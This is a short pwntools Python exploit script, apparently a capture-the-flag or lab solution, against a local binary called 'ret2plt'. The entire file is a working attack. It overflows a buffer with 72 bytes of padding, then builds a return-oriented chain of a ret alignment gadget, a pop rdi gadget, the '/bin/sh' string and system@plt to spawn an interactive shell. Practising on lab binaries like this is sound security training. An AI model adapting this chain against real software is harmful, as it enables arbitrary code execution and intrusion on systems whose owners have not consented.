#!usr/bin/env python3 

from pwn import * 

context.binary = elf =ELF("./ret2plt",checksec = False)

p = process(elf.path)

offset_ret = 72
ret_align = 0x000000000040101a
pop_rdi = elf.sym.pop_rdi_ret
binish = next(elf.search('/bin/sh\x00'))

payload = flat(
    b'A'*offset_ret,
    p64(ret_align),
    p64(pop_rdi),
    p64(binish),
    p64(elf.plt.system)
)

p.recvuntil("What would you like to order?")

p.send(payload)
p.interactive()